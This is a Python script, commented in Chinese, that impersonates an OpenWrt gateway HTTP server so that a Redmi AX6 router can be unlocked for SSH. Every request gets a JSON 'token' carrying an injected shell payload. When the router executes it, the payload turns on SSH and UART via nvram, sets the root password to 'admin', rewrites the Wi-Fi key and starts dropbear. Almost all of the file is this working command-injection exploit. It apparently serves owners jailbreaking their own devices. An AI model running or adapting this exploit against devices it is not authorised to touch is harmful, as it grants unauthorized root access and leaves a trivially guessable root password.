#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
假 OpenWrt 对端服务器 —— 红米 AX6 (RA69) 解锁 SSH 用

原理：
  AX6 执行 extendwifi_connect 后会以「中继」身份加入指定的 Wi-Fi，
  随后向网关 169.254.31.1 的 /cgi-bin/luci/api/xqsystem/token 索取 token，
  并把拿到的 token 拼进 shell 命令执行 —— token 里放的就是开 SSH 的命令。

用法：
  1. 在能开 Wi-Fi 热点的机器上，把热点网卡静态 IP 设为 169.254.31.1 / 24
  2. 以管理员身份运行：python fake_peer.py
  3. 看到 "AX6 已连上" 字样说明注入成功

注意：本脚本故意把所有路径都返回同一个 token，因为不同固件请求的路径略有差异。
"""
import http.server
import json
import sys

# 注入内容（三条互补，任一生效即可登入）：
#   1) 打开发 SSH/串口开关
#   2) 把 root 密码设为 admin
#   3) 把 5G Wi-Fi 密码设为 mkxqimage -I 的产物 —— 老固件里 SSH 密码跟着 Wi-Fi 密钥走
TOKEN = (
    "; nvram set ssh_en=1; nvram set uart_en=1; nvram set boot_wait=on; nvram commit; "
    "printf 'admin\\nadmin\\n' | passwd root; "
    "uci set wireless.@wifi-iface[0].key=`mkxqimage -I`; uci commit wireless; "
    'sed -i \'s/channel=.*/channel="debug"/g\' /etc/init.d/dropbear; '
    "/etc/init.d/dropbear enable; /etc/init.d/dropbear start; "
)

HIT = {"count": 0}


class Handler(http.server.BaseHTTPRequestHandler):
    server_version = "nginx"          # 伪装成 nginx，避免对端挑 UA
    sys_version = ""

    def log_message(self, fmt, *args):
        pass

    def _reply(self):
        HIT["count"] += 1
        body = json.dumps({"code": 0, "token": TOKEN}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
        print(f"\n[命中 #{HIT['count']}] {self.command} {self.path} 来自 {self.client_address[0]}")
        print("  已返回注入 token，AX6 应当正在执行开 SSH 命令")

    def do_GET(self):
        self._reply()

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        if n:
            self.rfile.read(n)
        self._reply()

    def do_HEAD(self):
        self._reply()


def main():
    port = 80
    host = "0.0.0.0"
    if len(sys.argv) > 1:
        host = sys.argv[1]
    print(f"监听 {host}:{port} ...")
    print("等待 AX6 请求 /cgi-bin/luci/api/xqsystem/token")
    srv = http.server.ThreadingHTTPServer((host, port), Handler)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\n已停止")


if __name__ == "__main__":
    main()
